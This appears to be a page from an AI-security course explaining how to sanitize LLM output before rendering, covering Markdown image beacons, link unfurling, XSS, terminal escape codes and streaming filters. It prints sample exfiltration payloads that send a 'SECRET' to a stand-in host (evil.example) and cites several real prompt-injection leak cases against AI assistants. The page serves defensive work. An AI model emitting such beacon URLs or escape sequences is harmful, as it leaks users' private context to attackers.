<!-- asp:meta id=K21 level=201 status=reviewed last_reviewed=2026-11 template=technique -->
# Output encoding & safe rendering

> **ASP-K21** · 🟡 201 · Family: output · Maturity: ✅ production · Status: ✅ Reviewed · Last reviewed: 2026-11

## The intuition

**Rendering raw LLM output straight into a browser DOM, Markdown viewer, or developer terminal lets prompt injection execute XSS, steal secrets via image beacons, or overwrite clipboards silently (`A05`, `A06`).** Even if an agent has **zero** exfiltration tools, an unguarded `![img](https://evil.example/?q=SECRET)` image fetch or `OSC 52` terminal escape code steals context the instant the answer displays on screen (`Lab L03`, `EchoLeak`, `Terminal DiLLMa`). Treat **every model string as untrusted user input at render time (`F13`)**: disable external image loads & link unfurling, apply strict **CSP** and DOM sanitization, and strip terminal ANSI/OSC sequences.

## The picture

```mermaid
flowchart LR
    classDef untrusted fill:#ffebe9,stroke:#cf222e,color:#82071e
    classDef control fill:#fff8c5,stroke:#9a6700,color:#4d2d00
    classDef trusted fill:#dafbe1,stroke:#1a7f37,color:#116329

    Out["🤖 Raw LLM Reply<br/>![t](https://evil.example/leak?x=SECRET)<br/>&lt;script&gt; · ESC]52 clipboard"]:::untrusted --> Pipe{"🟨 Safe Rendering Gate:<br/>1 · Strip/Proxy External Images & Unfurl (L03)<br/>2 · Strict CSP + Clean HTML Sanitizer<br/>3 · Strip ANSI / OSC Sequences"}:::control
    Pipe --> Web["🟩 Safe Markdown / Typed JSON Card<br/>(no dynamic external GETs)"]:::trusted
    Pipe --> CLI["🟩 Plain Clean Terminal Text"]:::trusted
    linkStyle 1,2 stroke:#1a7f37,stroke-width:2px
```

Notice the direct payoff on **`Lab L03`** and **`ForcedLeak` (`B11`)**: turning off dynamic image/anchor rendering closes browser-based exfiltration channels without breaking plain prose answers.

## How it works

1. **Block or neutralize external Markdown images & reference links (`EchoLeak B01`, `Slack AI`, `Lab L03`):** Parse with CommonMark/structural tokenizers (`avoid naive [^)]* regexes broken by nested parens ![x](https://a/(1)), protocol-relative //links, reference defs [img][ref], and unclosed <img tags!`). Strip external images/clickable exfil URLs inside untrusted sessions and enforce `img-src 'none'` / strict static host **CSP (`F15`)**, pruning expired/abandoned CSP domains (`ForcedLeak`, `B11`).
2. **Disable automatic link-preview unfurling (`A05`, `CamoLeak`):** Prevent chat apps and webhook renderers from auto-fetching arbitrary links (`GET`) emitted inside assistant outputs. Keep clickable links clearly tagged with origin warnings (`target="_blank" rel="noopener noreferrer"`).
3. **Render structured schemas & harden HTML/math sanitizers (`GitLab Duo`):** Prefer returning typed JSON fields to native frontend components instead of executing free-form HTML, SVG, or KaTeX math plugins where mismatched parser assumptions bypass DOMPurify (`PI-09 GitLab Duo`, May 2025).
4. **Strip terminal ANSI / OSC escape sequences (`Terminal DiLLMa`, `Rehberger`, Dec 2024):** Strip control characters (`\x1b`, `\x9b`, OSC 52 clipboard writes, cursor overwrites, title mutations) from LLM responses and tool logs before writing to developer STDOUT (`A03`, `A06`).

### Streaming output sanitization (`SSE` / `WebSockets`)

Production chat UIs stream token deltas over SSE/WebSockets for fast time-to-first-token (`TTFT`), which breaks naive single-buffer `filter_output()` (`running regexes per chunk misses "![a](https://" + "evil.example)" or "sk-" + "live_..."`, while full-response buffering kills streaming UX):

- **Server-side sliding lookbehind buffer:** Hold back ambiguous partial tokens (`[`/`!`, `<`, `sk-`/`FLAG{`, `\x1b` ESC prefixes, or open link parentheses) in a small bounded tail buffer until either the construct closes (`and can be stripped/redacted`) or exceeds a safe non-matching boundary before flushing upstream SSE bytes (`K19`).
- **Frontend deterministic backstop:** Always pair streaming SSE with strict browser **CSP (`img-src 'none'`, `default-src 'self'`)** and a custom **Markdown AST renderer (`e.g. react-markdown` with raw HTML disabled and `img`/`a` URL-scheme allowlisting)** so even partially flushed tokens can never trigger external image fetches or script execution in the DOM.

## What it stops — and what it doesn't

| Stops | Does not stop |
|---|---|
| Silent **Markdown image & link-unfurl exfiltration** (`Lab L03`, `Writer.com`, `Slack AI`, `EchoLeak`), stale-domain CSP leaks (`ForcedLeak`), KaTeX/HTML injection (`GitLab Duo`), and terminal clipboard hijacks (`Terminal DiLLMa`) | Intentional clickable links a human user explicitly clicks anyway (`social engineering` -> pair with domain allowlists `K18` + user warnings `D06`) |
| Unintended XSS & UI spoofing inside chat widgets (`F14`, `F15`) | Exfiltration sent via **server-side tool calls** like `send_email` / `run_webhook` (`require D04 / K13 / K18`) |

## Costs & trade-offs

- **Rich UI features vs zero-click leaks:** Teams wanting live external charts, remote badges, or rich previews must route approved static media through authenticated/signed image proxies (`and scrub query-string secrets`) rather than allowing arbitrary model-generated `https://` URLs.
- **Parser consistency:** Ensure sanitizer and browser renderer use identical Markdown/HTML dialects (`CommonMark` pure text vs raw HTML passthrough disabled) to avoid mXSS / DOMPurify bypass gaps (`GitLab Duo`).

## Where it comes from

- **Classic origins:** OWASP XSS Prevention & Content Security Policy (`F13`, `F15`).
- **AI disclosures:** PromptArmor (*Slack AI*, *Writer.com*), Embrace The Red (*Terminal DiLLMa*, Dec 6, 2024; *Bard*; *ChatGPT*), Legit Security (*GitLab Duo*, May 2025; *CamoLeak*, Sep 2025), and `ForcedLeak` (`Noma Security`, Sep 2025).

## Related techniques

- [A05 · Data exfiltration channels](../../04-attack-classes/A05-exfiltration-channels/README.md) · [A06 · Improper output handling](../../04-attack-classes/A06-improper-output-handling/README.md) · [F15 · Web platform security](../../01-security-fundamentals/F15-web-platform-security.md)
- [K18 · Egress control](K18-egress-control.md) · **Break-and-Fix lab:** [L03 · Markdown image exfil](../../labs/L03-markdown-image-exfil/README.md)

---
<!-- BEGIN:NAV -->
[⬅ Prev: K20 · Scoped, short-lived credentials](K20-scoped-credentials.md) · [📚 Part 7B](README.md) · [Next: K22 · Canonicalization & invisible-character stripping ➡](K22-canonicalization.md) · [🏠 Home](../../README.md)
<!-- END:NAV -->
